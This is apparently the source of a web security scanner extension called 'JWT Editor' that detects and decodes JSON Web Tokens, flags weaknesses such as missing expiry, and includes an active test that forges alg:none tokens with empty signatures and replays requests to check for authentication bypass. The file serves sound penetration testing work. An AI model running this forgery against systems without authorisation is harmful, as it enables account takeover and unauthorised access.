// JWT Editor — JWT token detection, decoding, and active attack testing
// Passive: Detects JWT tokens in responses and checks for security weaknesses.
// Active: Tests alg:none forgery, decodes tokens, scans for issues.

registerExtenderCallbacks({
    extensionName: "JWT Editor",
    extensionDescription: "Detects, decodes, and attacks JWT tokens — including alg:none forgery and weakness scanning",
    extensionVersion: "2.0.0",
    extensionAuthor: "Pry"
});

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            return headers[keys[i]];
        }
    }
    return null;
}

function base64urlDecode(str) {
    var padded = str.replace(/-/g, "+").replace(/_/g, "/");
    while (padded.length % 4 !== 0) {
        padded += "=";
    }
    try {
        return helpers.base64Decode(padded);
    } catch (e) {
        return null;
    }
}

function base64urlEncode(str) {
    var encoded = helpers.base64Encode(str);
    // Convert standard base64 to base64url
    encoded = encoded.replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
    return encoded;
}

function safeJsonParse(str) {
    if (!str) return null;
    try {
        return JSON.parse(str);
    } catch (e) {
        return null;
    }
}

var weakAlgorithms = ["HS256", "HS384", "HS512"];
var noneAlgorithms = ["none", "None", "NONE", "nOnE"];

function analyzeJWT(token, url, source) {
    var issues = [];
    var parts = token.split(".");
    if (parts.length < 2) return issues;

    var headerStr = base64urlDecode(parts[0]);
    var payloadStr = base64urlDecode(parts[1]);
    var header = safeJsonParse(headerStr);
    var payload = safeJsonParse(payloadStr);

    if (!header) return issues;

    var alg = header.alg || "unknown";
    var typ = header.typ || "unknown";

    // Check for alg:none vulnerability
    var isNone = false;
    for (var i = 0; i < noneAlgorithms.length; i++) {
        if (alg === noneAlgorithms[i]) {
            isNone = true;
            break;
        }
    }

    if (isNone) {
        issues.push({
            name: "JWT Algorithm None Vulnerability",
            detail: "JWT token found in " + source + " uses algorithm 'none', allowing token forgery without a secret key. " +
                "Header: " + headerStr + " | Source: " + url,
            severity: "high",
            confidence: "certain",
            remediation: "Reject JWTs with alg:none on the server side. Whitelist only specific allowed algorithms (e.g., RS256, ES256).",
            url: url
        });
        return issues;
    }

    // Check for weak symmetric algorithms
    var isWeakAlg = false;
    for (var w = 0; w < weakAlgorithms.length; w++) {
        if (alg === weakAlgorithms[w]) {
            isWeakAlg = true;
            break;
        }
    }

    if (isWeakAlg) {
        issues.push({
            name: "JWT Uses Weak Symmetric Algorithm: " + alg,
            detail: "JWT token in " + source + " uses symmetric algorithm '" + alg + "' which may be vulnerable to brute-force " +
                "attacks if a weak secret key is used. Consider asymmetric algorithms (RS256, ES256). Source: " + url,
            severity: "medium",
            confidence: "tentative",
            remediation: "Use asymmetric algorithms (RS256, ES256) instead of symmetric HMAC algorithms, or ensure a strong secret key (256+ bits).",
            url: url
        });
    }

    // Check token expiration
    if (payload) {
        var now = Math.floor(Date.now() / 1000);

        if (!payload.exp) {
            issues.push({
                name: "JWT Token Without Expiration",
                detail: "JWT token in " + source + " does not contain an 'exp' (expiration) claim. " +
                    "Tokens without expiration never expire and can be replayed indefinitely. Algorithm: " + alg + " | Source: " + url,
                severity: "medium",
                confidence: "certain",
                remediation: "Always include an 'exp' claim in JWT tokens with a reasonable expiration time.",
                url: url
            });
        } else if (payload.exp < now) {
            issues.push({
                name: "JWT Token Expired",
                detail: "JWT token in " + source + " has expired (exp: " + payload.exp + ", now: " + now + "). " +
                    "If the server still accepts this token, it indicates improper expiration validation. Algorithm: " + alg + " | Source: " + url,
                severity: "info",
                confidence: "certain",
                remediation: "Verify that the server properly rejects expired tokens.",
                url: url
            });
        }

        // Check for missing issuer
        if (!payload.iss) {
            issues.push({
                name: "JWT Token Missing Issuer",
                detail: "JWT token in " + source + " lacks an 'iss' (issuer) claim, which can make token validation less strict. " +
                    "Algorithm: " + alg + " | Source: " + url,
                severity: "info",
                confidence: "certain",
                remediation: "Include an 'iss' claim and validate it server-side to prevent token misuse across services.",
                url: url
            });
        }
    }

    // Info-level detection for normal JWT
    if (issues.length === 0) {
        issues.push({
            name: "JWT Token Detected",
            detail: "JWT token found in " + source + ". Algorithm: " + alg + ", Type: " + typ +
                (payload && payload.iss ? ", Issuer: " + payload.iss : "") +
                (payload && payload.exp ? ", Expires: " + payload.exp : "") +
                " | Source: " + url,
            severity: "info",
            confidence: "certain",
            remediation: "Ensure JWT tokens are transmitted securely and validated properly on the server side.",
            url: url
        });
    }

    return issues;
}

var jwtPattern = /eyJ[a-zA-Z0-9_\-]+\.eyJ[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]*/g;

// ========== PASSIVE DETECTION ==========

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!resp || !req || !req.url) return [];

        var url = req.url;
        var issues = [];

        // Check Authorization header
        var authHeader = getHeader(resp.headers, "Authorization");
        if (!authHeader) {
            authHeader = getHeader(req.headers, "Authorization");
        }
        if (authHeader) {
            var bearerMatch = /[Bb]earer\s+(eyJ[a-zA-Z0-9_\-]+\.eyJ[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]*)/.exec(authHeader);
            if (bearerMatch) {
                var authIssues = analyzeJWT(bearerMatch[1], url, "Authorization header");
                for (var a = 0; a < authIssues.length; a++) {
                    issues.push(authIssues[a]);
                }
            }
        }

        // Check Set-Cookie headers for JWTs
        var setCookie = getHeader(resp.headers, "Set-Cookie");
        if (setCookie) {
            jwtPattern.lastIndex = 0;
            var cookieMatch;
            while ((cookieMatch = jwtPattern.exec(setCookie)) !== null) {
                var cookieIssues = analyzeJWT(cookieMatch[0], url, "Set-Cookie header");
                for (var c = 0; c < cookieIssues.length; c++) {
                    issues.push(cookieIssues[c]);
                }
            }
        }

        // Check response body for JWTs
        if (resp.body && resp.body.length > 10) {
            jwtPattern.lastIndex = 0;
            var bodyMatch;
            var bodyCount = 0;
            while ((bodyMatch = jwtPattern.exec(resp.body)) !== null && bodyCount < 10) {
                var bodyIssues = analyzeJWT(bodyMatch[0], url, "response body");
                for (var b = 0; b < bodyIssues.length; b++) {
                    issues.push(bodyIssues[b]);
                }
                bodyCount++;
            }
        }

        if (issues.length > 0) {
            callbacks.printOutput("[JWT Editor] Found " + issues.length + " JWT finding(s) at " + url);
        }
        return issues;
    }
});

// ========== HELPER: Extract JWT from request data ==========

function extractJWTFromRequest(requestData) {
    if (!requestData) return null;

    // Check Authorization header
    var headers = requestData.headers || {};
    var authHeader = getHeader(headers, "Authorization");
    if (authHeader) {
        var bearerMatch = /[Bb]earer\s+(eyJ[a-zA-Z0-9_\-]+\.eyJ[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]*)/.exec(authHeader);
        if (bearerMatch) return { token: bearerMatch[1], source: "Authorization header" };
    }

    // Check Cookie header
    var cookie = getHeader(headers, "Cookie");
    if (cookie) {
        jwtPattern.lastIndex = 0;
        var cookieMatch = jwtPattern.exec(cookie);
        if (cookieMatch) return { token: cookieMatch[0], source: "Cookie header" };
    }

    // Check body
    var body = requestData.body || "";
    if (body.length > 10) {
        jwtPattern.lastIndex = 0;
        var bodyMatch = jwtPattern.exec(body);
        if (bodyMatch) return { token: bodyMatch[0], source: "request body" };
    }

    // Check URL
    var url = requestData.url || "";
    jwtPattern.lastIndex = 0;
    var urlMatch = jwtPattern.exec(url);
    if (urlMatch) return { token: urlMatch[0], source: "URL" };

    return null;
}

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

callbacks.addContextMenuItem("Decode JWT Token", "decode-jwt");
callbacks.registerContextMenuHandler("decode-jwt", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Decoding JWT Token ===");

    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) {
        // Try fetching the URL and looking for JWTs in the response
        callbacks.printOutput("[JWT Editor] No JWT found in request data. Fetching " + targetURL + "...");
        var resp = helpers.makeHttpRequest("GET", targetURL, (requestData && requestData.headers) || {}, "");
        if (resp && resp.body) {
            jwtPattern.lastIndex = 0;
            var match = jwtPattern.exec(resp.body);
            if (match) {
                jwtInfo = { token: match[0], source: "response body" };
            }
            // Also check response headers
            if (!jwtInfo) {
                var respAuth = getHeader(resp.headers, "Authorization");
                if (respAuth) {
                    var bm = /[Bb]earer\s+(eyJ[a-zA-Z0-9_\-]+\.eyJ[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]*)/.exec(respAuth);
                    if (bm) jwtInfo = { token: bm[1], source: "response Authorization header" };
                }
            }
        }
    }

    if (!jwtInfo) {
        callbacks.printOutput("[JWT Editor] No JWT token found in request or response.");
        return null;
    }

    var token = jwtInfo.token;
    var parts = token.split(".");
    callbacks.printOutput("[JWT Editor] Token found in " + jwtInfo.source);
    callbacks.printOutput("[JWT Editor] Token: " + token.substring(0, 50) + "...");

    var headerStr = base64urlDecode(parts[0]);
    var payloadStr = base64urlDecode(parts[1]);
    var header = safeJsonParse(headerStr);
    var payload = safeJsonParse(payloadStr);

    callbacks.printOutput("[JWT Editor] --- HEADER ---");
    callbacks.printOutput(headerStr ? JSON.stringify(header, null, 2) : "(decode failed)");
    callbacks.printOutput("[JWT Editor] --- PAYLOAD ---");
    callbacks.printOutput(payloadStr ? JSON.stringify(payload, null, 2) : "(decode failed)");
    callbacks.printOutput("[JWT Editor] --- SIGNATURE ---");
    callbacks.printOutput(parts.length > 2 ? parts[2] : "(none)");

    if (payload) {
        if (payload.exp) {
            var expDate = new Date(payload.exp * 1000);
            var now = Date.now();
            var expired = payload.exp * 1000 < now;
            callbacks.printOutput("[JWT Editor] Expires: " + expDate.toISOString() + (expired ? " [EXPIRED]" : " [VALID]"));
        } else {
            callbacks.printOutput("[JWT Editor] WARNING: No expiration claim (exp) — token never expires");
        }
        if (payload.iat) {
            callbacks.printOutput("[JWT Editor] Issued at: " + new Date(payload.iat * 1000).toISOString());
        }
        if (payload.iss) callbacks.printOutput("[JWT Editor] Issuer: " + payload.iss);
        if (payload.sub) callbacks.printOutput("[JWT Editor] Subject: " + payload.sub);
        if (payload.aud) callbacks.printOutput("[JWT Editor] Audience: " + payload.aud);
    }
    if (header) {
        callbacks.printOutput("[JWT Editor] Algorithm: " + (header.alg || "none"));
        if (header.kid) callbacks.printOutput("[JWT Editor] Key ID: " + header.kid);
        if (header.jku) callbacks.printOutput("[JWT Editor] JWK Set URL: " + header.jku + " [potential SSRF target]");
    }

    callbacks.printOutput("[JWT Editor] === Decode complete ===\n");
    return null;
});

callbacks.addContextMenuItem("Test alg:none Attack", "test-alg-none");
callbacks.registerContextMenuHandler("test-alg-none", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Testing alg:none Attack on " + targetURL + " ===");

    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) {
        callbacks.printOutput("[JWT Editor] No JWT token found in request data. Cannot test alg:none.");
        callbacks.printOutput("[JWT Editor] Tip: Right-click a request that contains a JWT token in its Authorization or Cookie header.");
        return null;
    }

    var originalToken = jwtInfo.token;
    var parts = originalToken.split(".");
    if (parts.length < 2) {
        callbacks.printOutput("[JWT Editor] Invalid JWT format.");
        return null;
    }

    var payloadStr = base64urlDecode(parts[1]);
    var payload = safeJsonParse(payloadStr);
    if (!payload) {
        callbacks.printOutput("[JWT Editor] Could not decode JWT payload.");
        return null;
    }

    var headerStr = base64urlDecode(parts[0]);
    var header = safeJsonParse(headerStr);
    callbacks.printOutput("[JWT Editor] Original algorithm: " + (header ? header.alg : "unknown"));
    callbacks.printOutput("[JWT Editor] Original token source: " + jwtInfo.source);

    var findings = [];
    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    // Get baseline response with original token
    callbacks.printOutput("[JWT Editor] Fetching baseline with original token...");
    var baseline = helpers.makeHttpRequest(method, targetURL, originalHeaders, body);
    if (!baseline || !baseline.status) {
        callbacks.printOutput("[JWT Editor] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[JWT Editor] Baseline: HTTP " + baseline.status);

    // Forge tokens with alg:none variants
    var algNoneVariants = [
        { alg: "none", desc: "alg:none (lowercase)" },
        { alg: "None", desc: "alg:None (capitalized)" },
        { alg: "NONE", desc: "alg:NONE (uppercase)" },
        { alg: "nOnE", desc: "alg:nOnE (mixed case)" }
    ];

    for (var v = 0; v < algNoneVariants.length; v++) {
        var variant = algNoneVariants[v];
        // Build forged header with alg:none
        var forgedHeader = {};
        if (header) {
            var hKeys = Object.keys(header);
            for (var hk = 0; hk < hKeys.length; hk++) {
                forgedHeader[hKeys[hk]] = header[hKeys[hk]];
            }
        }
        forgedHeader.alg = variant.alg;

        // Encode: header.payload. (empty signature)
        var forgedToken = base64urlEncode(JSON.stringify(forgedHeader)) + "." + base64urlEncode(JSON.stringify(payload)) + ".";

        // Replace the token in the request
        var forgedHeaders = {};
        var oKeys = Object.keys(originalHeaders);
        for (var ok = 0; ok < oKeys.length; ok++) {
            var hval = originalHeaders[oKeys[ok]];
            // Replace the original token with the forged one
            if (hval.indexOf(originalToken) !== -1) {
                forgedHeaders[oKeys[ok]] = hval.replace(originalToken, forgedToken);
            } else {
                forgedHeaders[oKeys[ok]] = hval;
            }
        }

        var forgedBody = body;
        if (forgedBody.indexOf(originalToken) !== -1) {
            forgedBody = forgedBody.replace(originalToken, forgedToken);
        }

        callbacks.printOutput("[JWT Editor] Testing " + variant.desc + "...");
        var resp = helpers.makeHttpRequest(method, targetURL, forgedHeaders, forgedBody);
        if (!resp || !resp.status) continue;

        callbacks.printOutput("[JWT Editor] " + variant.desc + ": HTTP " + resp.status);

        // If the forged token gets the same success response, it is vulnerable
        if (resp.status >= 200 && resp.status < 400 && resp.status === baseline.status) {
            var baseLen = baseline.body ? baseline.body.length : 0;
            var respLen = resp.body ? resp.body.length : 0;
            var similar = Math.abs(baseLen - respLen) < Math.max(50, baseLen * 0.1);

            if (similar) {
                callbacks.printOutput("[JWT Editor] CRITICAL: " + variant.desc + " ACCEPTED! Server does not validate JWT signature!");
                helpers.reportFinding(
                    "JWT alg:none Attack Successful",
                    "high",
                    "The server at " + targetURL + " accepted a JWT token with '" + variant.alg +
                    "' algorithm and an empty signature. This means any user can forge JWT tokens " +
                    "without knowing the secret key, leading to full authentication bypass.\n" +
                    "Original token (truncated): " + originalToken.substring(0, 40) + "...\n" +
                    "Forged token: " + forgedToken.substring(0, 40) + "...\n" +
                    "Both returned HTTP " + resp.status + " with similar response sizes.",
                    targetURL
                );
                findings.push({ name: "JWT alg:none bypass (" + variant.desc + ")", severity: "high", url: targetURL });
            }
        } else if (resp.status === 401 || resp.status === 403) {
            callbacks.printOutput("[JWT Editor] " + variant.desc + " rejected (HTTP " + resp.status + ") — server validates signatures.");
        }
    }

    callbacks.printOutput("[JWT Editor] === alg:none test complete: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.addContextMenuItem("Scan for JWT Issues", "scan-jwt");
callbacks.registerContextMenuHandler("scan-jwt", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Scanning JWT Issues at " + targetURL + " ===");

    // First try extracting from request data
    var jwtInfo = extractJWTFromRequest(requestData);

    // If not found, fetch the page and look for JWTs
    if (!jwtInfo) {
        callbacks.printOutput("[JWT Editor] No JWT in request data. Fetching page to scan for JWTs...");
        var resp = helpers.makeHttpRequest("GET", targetURL, (requestData && requestData.headers) || {}, "");
        if (resp) {
            // Check response headers
            var respAuth = getHeader(resp.headers, "Authorization");
            if (respAuth) {
                var bm = /[Bb]earer\s+(eyJ[a-zA-Z0-9_\-]+\.eyJ[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]*)/.exec(respAuth);
                if (bm) jwtInfo = { token: bm[1], source: "response Authorization header" };
            }
            var setCookie = getHeader(resp.headers, "Set-Cookie");
            if (!jwtInfo && setCookie) {
                jwtPattern.lastIndex = 0;
                var cm = jwtPattern.exec(setCookie);
                if (cm) jwtInfo = { token: cm[0], source: "Set-Cookie header" };
            }
            if (!jwtInfo && resp.body) {
                jwtPattern.lastIndex = 0;
                var bm2 = jwtPattern.exec(resp.body);
                if (bm2) jwtInfo = { token: bm2[0], source: "response body" };
            }
        }
    }

    if (!jwtInfo) {
        callbacks.printOutput("[JWT Editor] No JWT tokens found in request or response.");
        return null;
    }

    callbacks.printOutput("[JWT Editor] JWT found in " + jwtInfo.source);
    var allIssues = analyzeJWT(jwtInfo.token, targetURL, jwtInfo.source);

    for (var i = 0; i < allIssues.length; i++) {
        var issue = allIssues[i];
        callbacks.printOutput("[JWT Editor] " + issue.severity.toUpperCase() + ": " + issue.name);
        if (issue.severity !== "info") {
            helpers.reportFinding(issue.name, issue.severity, issue.detail, targetURL);
        }
    }

    callbacks.printOutput("[JWT Editor] === JWT scan complete: " + allIssues.length + " finding(s) ===\n");
    return allIssues.length > 0 ? allIssues : null;
});

callbacks.printOutput("[JWT Editor] Extension loaded — passive JWT detection + 3 active tests (decode, alg:none, scan)");
